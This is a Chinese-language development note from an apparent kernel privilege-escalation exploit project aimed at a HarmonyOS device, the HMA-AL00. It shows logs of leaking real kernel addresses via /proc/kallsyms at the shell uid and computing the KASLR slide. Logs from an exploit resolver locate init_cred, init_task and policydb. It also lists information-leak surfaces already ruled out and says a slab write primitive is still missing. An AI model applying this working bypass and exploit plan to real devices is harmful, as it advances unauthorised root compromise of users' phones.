# KASLR slide 与信息泄露面（uid 2000 实测）

> 这一节推翻了原计划里最重的一块工作：**不需要 fake sched_class 回读来求 slide**。
> 实测环境：QEMU + 原厂内核，进程先 `setuid(2000)`（Android shell uid）再读。

## 结论：`/proc/kallsyms` 在 uid 2000 下仍返回真实地址

```
[ky] uid=2000
[ky] _text                      ffffff95b1280000 T _text
[ky] rt_mutex_adjust_prio_chain ffffff95b131e3b0 t rt_mutex_adjust_prio_chain
[ky] init_task                  ffffff95b35f32c0 D init_task
[ky] init_cred                  ffffff95b36030c0 D init_cred
[ky] policydb                   ffffff95b3b4d5c8 B policydb
[ky] sysctl_bootid              ffffff95b3b8c100 b sysctl_bootid
[ky] scanned 164864 symbols, matched 10
```

日志：`work/logs/ksym1.log`

原因：`kptr_restrict` 默认为 **0**（`lib/vsprintf.c:1346` `int kptr_restrict __read_mostly;`
零初始化，且 HarmonyOS 没改默认值）。

于是 slide 就是一次减法：

```
slide = _text - KIMAGE_TEXT_BASE
      = 0xffffff95b1280000 - 0xffffff8008080000
      = 0x15a9200000          (2 MiB 对齐 ✓)
```

`exploit/src/kres.c` 实现了这个解析器，自检结果：

```
[kr] slide = 0x4b1a00000  (2MB-aligned: yes)
[kr] init_cred        computed=0xffffff84bbe030c0 kallsyms=0xffffff84bbe030c0 MATCH
[kr] init_task        computed=0xffffff84bbdf32c0 kallsyms=0xffffff84bbdf32c0 MATCH
[kr] policydb         computed=0xffffff84bc34d5c8 kallsyms=0xffffff84bc34d5c8 MATCH
[kr] resolver agrees with kallsyms
```

日志：`work/logs/kres3.log`

## 这省掉了什么

| 原计划 | 现在 |
|---|---|
| 用 fake `sched_class` + `rb_erase` 回读写 slide（需要先有写原语） | **删除**。直接读 kallsyms |
| 2 MiB 对齐搜索 / 合法性校验 | **删除**。slide 天然对齐 |
| 真机阶段“换 slide” | **变成“读一次 kallsyms”** |

> ⚠️ 这是**设备特定的**好消息：真机 HMA-AL00 的同一份 config 里
> `CONFIG_SECURITY_DMESG_RESTRICT=y`（dmesg 被挡），但 `kptr_restrict` 没被改。
> 真机跑之前应先用 `bash scripts/probe-device-leaks.sh` 确认一次。

## uid 2000 下**不可用**的面（已排除，别再试）

| 面 | 结果 |
|---|---|
| `/proc/self/stack` | Permission denied |
| `/proc/self/syscall` | Permission denied |
| `/proc/timer_list` | Permission denied |
| `/proc/slabinfo` | Permission denied |
| `/proc/vmallocinfo` | Permission denied |
| `/proc/iomem` | 地址被抹成 `00000000` |
| `/proc/self/stat` 的 kstkesp | arm64 上 `KSTK_ESP` = `user_stack_pointer(task_pt_regs())`，**只有用户态 SP**，不是内核栈 |
| `dmesg` | `dmesg_restrict=1` |
| `perf_event_open` | `perf_event_paranoid=3` |

`/proc/sched_debug` 可读但只是版本行（被裁剪过）。

## 还缺什么

kallsyms 给了**代码/数据地址**，但**没有给“我们能控制内容的内核内存地址”**。
写原语仍需要一个已知地址且内容可控的内核缓冲区，这就是页回收/slab
那一步仍然必须做的原因。
